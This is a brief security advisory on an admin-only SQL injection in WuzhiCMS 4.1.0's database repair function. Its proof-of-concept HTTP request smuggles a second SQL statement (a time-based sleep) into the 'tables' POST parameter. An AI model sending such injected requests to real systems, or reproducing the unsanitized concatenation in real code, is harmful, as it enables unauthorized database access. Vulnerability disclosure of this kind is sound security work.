# WuzhiCMS 4.1.0 — Database Repair SQL Injection (VULN-012)

| Field | Value |
|-------|-------|
| **Vendor** | WuzhiCMS |
| **Product** | WuzhiCMS |
| **Version** | 4.1.0 (and likely earlier) |
| **Type** | SQL Injection (CWE-89) |
| **Authentication** | Admin session required |

## Summary

The backend database repair function concatenates the `tables` POST parameter directly into `REPAIR TABLE` / `OPTIMIZE TABLE` statements without sanitization.

## Vulnerable SQL

```sql
REPAIR TABLE 【tables parameter】
-- or OPTIMIZE TABLE 【tables】
```

## Proof of Concept

```http
POST /index.php?m=database&f=index&v=public_repair&_su=wuzhicms HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=ADMIN_SESSION
Connection: close

operation=repair&tables=wz_member; SELECT sleep(5); --
```

## Note

- **Grey zone:** Requires backend admin session.
- **CVE-2023-46482** may already cover this issue.

## References

- PoC verification report § 数据库 repair SQLi
